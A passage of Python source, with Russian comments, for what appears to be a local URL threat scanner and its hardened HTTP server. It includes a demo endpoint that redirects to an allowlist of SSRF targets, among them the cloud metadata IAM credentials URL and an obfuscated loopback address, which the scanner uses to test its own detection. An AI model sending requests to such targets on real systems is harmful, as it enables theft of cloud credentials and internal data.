        fetch_res,
        url_res,
    )

    # Автоматическая эскалация на 2-й этап (Headless Playwright), если страница выглядит как пустой SPA-загрузчик
    # или содержит обфускацию: после рендеринга повторно запускаются ВСЕ анализаторы (Unpacker, DOM, JS, Web3)
    if (
        not headless_already_ran
        and not req.rendered_html
        and not fetch_res.error
        and not url_res.is_trusted_domain
        and fetch_res.final_url.startswith(("http://", "https://"))
    ):
        raw_doc = parse_html_document(fetch_res.html_text)
        vis_len = len(raw_doc.get_text(" ", strip=True, exclude_tags={"script", "style", "noscript"}))
        is_empty_spa_shell = vis_len < 40 and bool(all_scripts or fetch_res.external_script_urls)
        if is_empty_spa_shell or js_res.has_obfuscation:
            auto_hl = await inspect_with_headless_browser(fetch_res.final_url)
            if auto_hl.executed:
                headless_executed = True
                headless_findings.extend(auto_hl.findings)
                _merge_headless_result(fetch_res, auto_hl, extra_findings)
                all_scripts, unpack_res, dom_res, js_res, web3_res = _run_content_analyzers(
                    normalized_target,
                    fetch_res,
                    url_res,
                )

    target_scheme = urllib.parse.urlsplit(normalized_target).scheme.lower()
    is_non_web_action_scheme = target_scheme in {"mailto", "tel", "sms"}
    html_was_inspected = bool(
        is_non_web_action_scheme
        or req.skip_network_fetch
        or fetch_res.html_text.strip()
        or unpack_res.unpacked_fragments
        or extra_findings
    )

    risk_score, verdict, summary, sorted_findings = compute_contextual_risk(
        url_res=url_res,
        dom_res=dom_res,
        js_res=js_res,
        web3_res=web3_res,
        unpack_res=unpack_res,
        ssl_valid=fetch_res.ssl_valid,
        ssl_error=fetch_res.ssl_error,
        ssrf_redirect_blocked=fetch_res.ssrf_redirect_blocked,
        direct_malware_download=fetch_res.direct_malware_download,
        extra_findings=extra_findings,
        fetch_error=fetch_res.error,
        html_was_inspected=html_was_inspected,
        domain_age_days=rep_res.domain_age_days,
        ssl_cert_age_hours=fetch_res.ssl_cert_age_hours,
    )

    recommended_action = compute_recommended_action(verdict, risk_score, sorted_findings)
    scan_checks = _build_scan_checks(
        req=req,
        fetch_res=fetch_res,
        rep_res=rep_res,
        url_res=url_res,
        dom_res=dom_res,
        js_res=js_res,
        web3_res=web3_res,
        unpack_res=unpack_res,
        all_scripts=all_scripts,
        headless_executed=headless_executed,
        headless_findings=headless_findings,
        is_non_web_action_scheme=is_non_web_action_scheme,
        sorted_findings=sorted_findings,
    )
    duration_ms = int((time.perf_counter() - started) * 1000)
    now_iso = datetime.datetime.now(datetime.timezone.utc).isoformat()

    report = ScanReport(
        scan_id=str(uuid.uuid4()),
        target_url=normalized_target,
        final_url=fetch_res.final_url,
        timestamp=now_iso,
        cached=False,
        duration_ms=duration_ms,
        risk_score=risk_score,
        verdict=verdict,
        summary=summary,
        recommended_action=recommended_action,
        network=NetworkInfo(
            status_code=fetch_res.status_code,
            content_type=fetch_res.content_type,
            redirect_chain=fetch_res.redirect_chain,
            ip_address=fetch_res.ip_address,
            is_trusted_domain=url_res.is_trusted_domain,
            ssl_valid=fetch_res.ssl_valid,
            ssl_error=fetch_res.ssl_error,
            ssl_cert_age_hours=fetch_res.ssl_cert_age_hours,
            domain_age_days=rep_res.domain_age_days,
            fetch_error=fetch_res.error,
        ),
        findings=sorted_findings,
        dom_stats=dom_res.stats,
        checks=scan_checks,
    )

    storage.save_report(cache_key, report)
    metrics_registry.record_scan(report)
    return report


ALLOWED_SSRF_DEMO_TARGETS = {
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://127.0.0.1:8000/api/v1/history",
    "http://0x7f.1/secret",
}

DASHBOARD_CSP = (
    "default-src 'self'; "
    "script-src 'self'; "
    "style-src 'self'; "
    "img-src 'self' data:; "
    "connect-src 'self'; "
    "object-src 'none'; "
    "base-uri 'self'; "
    "frame-ancestors 'none'"
)

# Изоляция /demo/* в opaque origin (sandbox без allow-scripts и без allow-same-origin):
# страницы демо-стенда физически не могут исполнять JS или обращаться к cookie/API веб-панели на 127.0.0.1:8000
DEMO_SAFE_CSP = (
    "sandbox allow-popups; "
    "default-src 'none'; "
    "style-src 'unsafe-inline'; "
    "frame-ancestors 'none'"
)
DEMO_SANDBOX_CSP = (
    "sandbox; "
    "default-src 'none'; "
    "frame-ancestors 'none'"
)


def get_demo_csp(path: str) -> str:
    clean = path.rstrip("/")
    return DEMO_SAFE_CSP if clean == "/demo/safe-page" else DEMO_SANDBOX_CSP


class UrlCheckerHTTPRequestHandler(BaseHTTPRequestHandler):
    def setup(self) -> None:
        super().setup()
        # Защита от Slowloris DoS: ограничиваем время чтения медленных сокетов
        self.connection.settimeout(10.0)

    def log_message(self, format_str: str, *args) -> None:
        return

    def _send_common_security_headers(
        self,
        include_csp: bool = False,
        custom_csp: Optional[str] = None,
    ) -> None:
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("X-Frame-Options", "DENY")
        self.send_header("Referrer-Policy", "no-referrer")
        if custom_csp:
            self.send_header("Content-Security-Policy", custom_csp)
        elif include_csp:
            self.send_header("Content-Security-Policy", DASHBOARD_CSP)

    def _send_no_store_headers(self) -> None:
        self.send_header("Cache-Control", "no-store")
        self.send_header("Pragma", "no-cache")

    def _send_cors_headers(self) -> None:
        origin = self.headers.get("Origin")
        if origin and is_allowed_origin(origin):
            self.send_header("Access-Control-Allow-Origin", origin)
            self.send_header("Access-Control-Allow-Methods", "GET, POST, DELETE, OPTIONS")
            self.send_header(
                "Access-Control-Allow-Headers",
                "Content-Type, X-Scanner-Client, X-Scanner-Token",
            )
            self.send_header("Vary", "Origin")

    def _send_json(self, status_code: int, payload: object) -> None:
        raw = json.dumps(payload, ensure_ascii=False).encode("utf-8")
        self.send_response(status_code)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(raw)))
        self._send_no_store_headers()
        self._send_common_security_headers(include_csp=False)
        self._send_cors_headers()
        self.end_headers()
        self.wfile.write(raw)

    def _send_html(self, status_code: int, html: str, csp_policy: Optional[str] = None) -> None:
        raw = html.encode("utf-8")
        self.send_response(status_code)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(raw)))
        self._send_no_store_headers()
        self._send_common_security_headers(include_csp=False, custom_csp=csp_policy)
        self.end_headers()
        self.wfile.write(raw)

    def _enforce_security(self, path: str, method: str) -> bool:
        if not is_allowed_host(self.headers.get("Host")):
            self._send_json(403, {"detail": "Заголовок Host заблокирован защитой от DNS Rebinding."})
            return False

        if not path.startswith("/api/"):
            return True

        client_ip = self.client_address[0] if self.client_address else "127.0.0.1"
        ok, code, msg = verify_api_request_security(
            path=path,
            method=method,
            host_header=self.headers.get("Host"),
            origin_header=self.headers.get("Origin"),
            sec_fetch_site=self.headers.get("Sec-Fetch-Site"),
            client_header=self.headers.get("X-Scanner-Client"),
            token_header=self.headers.get("X-Scanner-Token"),
            cookie_header=self.headers.get("Cookie"),
            client_ip=client_ip,
        )
        if not ok:
            self._send_json(code, {"detail": msg})
            return False
        return True

    def do_OPTIONS(self) -> None:
        if not is_allowed_host(self.headers.get("Host")) or not is_allowed_origin(self.headers.get("Origin")):
            self._send_json(403, {"detail": "CORS preflight rejected."})
            return
        self.send_response(204)
        self._send_cors_headers()
        self.end_headers()

    def do_GET(self) -> None:
        parsed = urllib.parse.urlsplit(self.path)
        path = parsed.path

        if not self._enforce_security(path, "GET"):
            return

        if path == "/api/v1/health":
            intel_feeds.maybe_schedule_background_refresh()
            self._send_json(
                200,
                {
                    "status": "ok",
                    "version": APP_VERSION,
                    "service": "URL Checker Deep Scanner",
                    "capabilities": {
                        "aiodns": is_aiodns_available(),
                        "playwright": is_playwright_available(),
                        "feeds": intel_feeds.status(),
                        "accelerators": get_accelerators_status(),
                    },
                },
            )
            return

        if path == "/api/v1/auth/status":
            sid = extract_session_cookie(self.headers.get("Cookie"))
            self._send_json(200, {"authenticated": session_store.is_valid(sid)})
            return

        if path == "/api/v1/auth-bootstrap":
            self._send_json(200, {"token": API_TOKEN})
            return

        if path == "/api/v1/metrics":
            self._send_json(200, metrics_registry.snapshot())
            return

        if path == "/api/v1/demos":
            self._send_json(200, [d.model_dump() for d in get_demo_scenarios_list()])
            return

        if path == "/api/v1/history":
            qs = urllib.parse.parse_qs(parsed.query)
            raw_limit = qs.get("limit", ["25"])[0]
            try:
                limit = int(raw_limit)
            except ValueError:
                self._send_json(400, {"detail": "Параметр 'limit' должен быть целым числом."})
                return
            items = [r.model_dump() for r in storage.list_history(limit=limit)]
            self._send_json(200, items)
            return

        if path.startswith("/api/v1/scan/"):
            scan_id = urllib.parse.unquote(path.removeprefix("/api/v1/scan/"))
            rep = storage.get_by_id(scan_id)
            if not rep:
                self._send_json(404, {"detail": "Отчет о сканировании не найден"})
            else:
                self._send_json(200, rep.model_dump())
            return

        if path.rstrip("/") == "/demo/ssrf-redirect":
            qs = urllib.parse.parse_qs(parsed.query)
            requested_loc = qs.get(
                "target",
                ["http://169.254.169.254/latest/meta-data/iam/security-credentials/"],
            )[0]
            # Защита от Open Redirect и CRLF Injection: разрешены только фиксированные тестовые цели
            if "\r" in requested_loc or "\n" in requested_loc or requested_loc not in ALLOWED_SSRF_DEMO_TARGETS:
                self._send_json(400, {"detail": "Недопустимая цель для /demo/ssrf-redirect."})
                return
            self.send_response(302)
            self.send_header("Location", requested_loc)
            self.send_header("Content-Length", "0")
            self._send_no_store_headers()
            self.end_headers()
            return

        demo_html = resolve_demo_html(path)
        if demo_html is not None:
            self._send_html(200, demo_html, csp_policy=get_demo_csp(path))
            return

        rel_path = "index.html" if path in {"", "/"} else path.lstrip("/")
        target_file = (WEB_DIR / rel_path).resolve()
        # Безопасная проверка Path Traversal через is_relative_to (вместо уязвимого str.startswith)
        if not target_file.is_relative_to(WEB_DIR.resolve()) or not target_file.is_file():
            self._send_json(404, {"detail": "Ресурс не найден"})
            return

        mime, _ = mimetypes.guess_type(str(target_file))
        content = target_file.read_bytes()
        self.send_response(200)
        self.send_header("Content-Type", f"{mime or 'application/octet-stream'}; charset=utf-8")
        self.send_header("Content-Length", str(len(content)))
        self._send_common_security_headers(include_csp=(rel_path.endswith(".html")))
        self.end_headers()
        self.wfile.write(content)

    def _send_json_with_cookie(self, status_code: int, payload: object, cookie_value: str) -> None:
        raw = json.dumps(payload, ensure_ascii=False).encode("utf-8")
        self.send_response(status_code)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(raw)))
        self.send_header("Set-Cookie", cookie_value)
        self._send_no_store_headers()
        self._send_common_security_headers(include_csp=False)
        self._send_cors_headers()
        self.end_headers()
        self.wfile.write(raw)

    def do_POST(self) -> None:
        parsed = urllib.parse.urlsplit(self.path)
        if not self._enforce_security(parsed.path, "POST"):
            return

        # Авторизация веб-панели с выдачей HttpOnly; SameSite=Strict cookie (без хранения токена в localStorage)
        if parsed.path == "/api/v1/auth/login":
            client_ip = self.client_address[0] if self.client_address else "127.0.0.1"
            if auth_brute_force_guard.is_locked_out(client_ip):
                self._send_json(429, {"detail": "Слишком много неудачных попыток входа. Повторите через 60 секунд."})
                return
            try:
                length = int(self.headers.get("Content-Length", "0"))
                raw_body = self.rfile.read(min(max(length, 0), 4096))
                payload = json.loads(raw_body.decode("utf-8"))
                candidate = str(payload.get("token", "")).strip() if isinstance(payload, dict) else ""
            except Exception:
                self._send_json(400, {"detail": "Некорректный JSON-запрос авторизации."})
                return

            if not candidate or not hmac.compare_digest(candidate, API_TOKEN):
                auth_brute_force_guard.record_failure(client_ip)
                self._send_json(401, {"detail": "Неверный код сопряжения (X-Scanner-Token)."})
                return

            auth_brute_force_guard.reset(client_ip)
            sid = session_store.create()
            cookie_hdr = f"{SESSION_COOKIE_NAME}={sid}; HttpOnly; SameSite=Strict; Path=/; Max-Age={SESSION_TTL_SECONDS}"
            self._send_json_with_cookie(200, {"authenticated": True}, cookie_hdr)
            return

        if parsed.path == "/api/v1/auth/logout":
            sid = extract_session_cookie(self.headers.get("Cookie"))
            session_store.revoke(sid)
            clear_cookie = f"{SESSION_COOKIE_NAME}=; HttpOnly; SameSite=Strict; Path=/; Max-Age=0"
            self._send_json_with_cookie(200, {"authenticated": False}, clear_cookie)
            return

        if parsed.path == "/api/v1/auth/rotate-token":
            new_tok = rotate_api_token()
            new_sid = session_store.create()
            cookie_hdr = f"{SESSION_COOKIE_NAME}={new_sid}; HttpOnly; SameSite=Strict; Path=/; Max-Age={SESSION_TTL_SECONDS}"
            self._send_json_with_cookie(200, {"token": new_tok, "rotated": True}, cookie_hdr)
            return

        if parsed.path == "/api/v1/scan":
            # Читаем и валидируем JSON ДО захвата SCAN_SEMAPHORE (защита от Slowloris-исчерпания слотов)
            try:
                length = int(self.headers.get("Content-Length", "0"))
            except ValueError:
                self._send_json(400, {"detail": "Некорректный заголовок Content-Length."})
                return

            if length <= 0 or length > 5 * 1024 * 1024:
                self._send_json(400, {"detail": "Недопустимый размер тела запроса."})
                return

            try:
                raw_body = self.rfile.read(length)
            except TimeoutError:
                self._send_json(408, {"detail": "Превышено время чтения тела запроса."})
                return
            except OSError:
                self._send_json(400, {"detail": "Ошибка чтения тела запроса."})
                return

            try:
                payload = json.loads(raw_body.decode("utf-8"))
            except (UnicodeDecodeError, json.JSONDecodeError):
                self._send_json(400, {"detail": "Тело запроса должно быть валидным JSON."})
                return

            if not isinstance(payload, dict):
                self._send_json(400, {"detail": "JSON-запрос должен быть объектом."})
                return

            url_val = str(payload.get("url", "")).strip()
            if not url_val or len(url_val) > 4096:
                self._send_json(422, {"detail": "Поле 'url' обязательно и не должно превышать 4096 символов."})
                return

            rendered_html = payload.get("rendered_html")
            if rendered_html is not None and not isinstance(rendered_html, str):
                self._send_json(400, {"detail": "Поле 'rendered_html' должно быть строкой."})
                return

            if not SCAN_SEMAPHORE.acquire(blocking=False):
                metrics_registry.record_rate_limit()
                self._send_json(
                    429,
                    {"detail": "Превышен лимит одновременных сканирований. Повторите запрос через несколько секунд."},
                )
                return

            try:
                # simulated_domain_age_days намеренно НЕ принимается из HTTP-запроса (защита от отравления кэша)
                req = ScanRequest(
                    url=url_val,
                    rendered_html=rendered_html,
                    scan_external_scripts=bool(payload.get("scan_external_scripts", True)),
                    force_rescan=bool(payload.get("force_rescan", False)),
                    enable_reputation=bool(payload.get("enable_reputation", False)),
                    enable_headless=bool(payload.get("enable_headless", False)),
                    skip_network_fetch=bool(payload.get("skip_network_fetch", False)),
                )
                scan_timeout = 20.0 if req.enable_headless else 15.0
                report = run_async_task(execute_scan(req), timeout=scan_timeout)
                self._send_json(200, report.model_dump())
            except TimeoutError:
                self._send_json(504, {"detail": "Превышено время ожидания завершения сканирования."})
            except Exception:
                self._send_json(500, {"detail": "Внутренняя ошибка при обработке запроса сканирования."})
            finally:
                SCAN_SEMAPHORE.release()
            return

        self._send_json(404, {"detail": "Эндпоинт не найден"})

    def do_DELETE(self) -> None:
        parsed = urllib.parse.urlsplit(self.path)
        if not self._enforce_security(parsed.path, "DELETE"):
            return

        if parsed.path == "/api/v1/history":
            deleted = storage.clear_history()
            self._send_json(200, {"deleted": deleted})
            return

        self._send_json(404, {"detail": "Эндпоинт не найден"})


class BoundedThreadPoolHTTPServer(HTTPServer):
    """HTTP-сервер с ограниченным пулом потоков (защита от исчерпания потоков ОС при TCP-флуде)."""

    allow_reuse_address = True
    request_queue_size = 64

    def __init__(self, server_address, RequestHandlerClass, max_workers: int = 32) -> None:
        self._pool = ThreadPoolExecutor(max_workers=max_workers, thread_name_prefix="urlchecker-http")
        super().__init__(server_address, RequestHandlerClass)

    def process_request(self, request, client_address) -> None:
        self._pool.submit(self._handle_in_worker, request, client_address)

    def _handle_in_worker(self, request, client_address) -> None:
        try:
            self.finish_request(request, client_address)
        except Exception:
            self.handle_error(request, client_address)
        finally:
            self.shutdown_request(request)

    def server_close(self) -> None:
        try:
            self._pool.shutdown(wait=False, cancel_futures=True)
        finally:
            super().server_close()


def run_builtin_server(host: str = "127.0.0.1", port: int = 8000) -> None:
    server = BoundedThreadPoolHTTPServer((host, port), UrlCheckerHTTPRequestHandler, max_workers=32)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        try:
            run_async_task(shutdown_headless_pool(), timeout=5.0)
        except Exception:
            pass
        server.server_close()
